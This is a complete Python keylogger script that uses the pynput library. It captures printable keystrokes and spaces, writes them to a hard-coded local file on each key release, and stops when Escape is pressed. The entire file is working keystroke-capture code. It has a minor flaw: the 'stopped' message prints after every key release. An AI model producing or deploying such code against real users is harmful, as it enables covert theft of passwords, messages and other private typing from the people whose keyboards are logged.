from pynput import keyboard
import string

log = ""
def on_press(key):
    global log
    try:
        # Ensure key.char is not None
        if key.char is not None and key.char in string.printable:
            log += key.char
    except AttributeError:
        if key == keyboard.Key.space:
            log += " "

def on_release(key):
    with open("C:/Users/tauru/Downloads/DLDS_DLPS/keylogger/keylog.txt", "w") as f:
        f.write(log)
    print("Keylogger stopped. Log saved to keylog.txt")
    if key == keyboard.Key.esc:
        return False  # Stop listener
    
with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
    listener.join()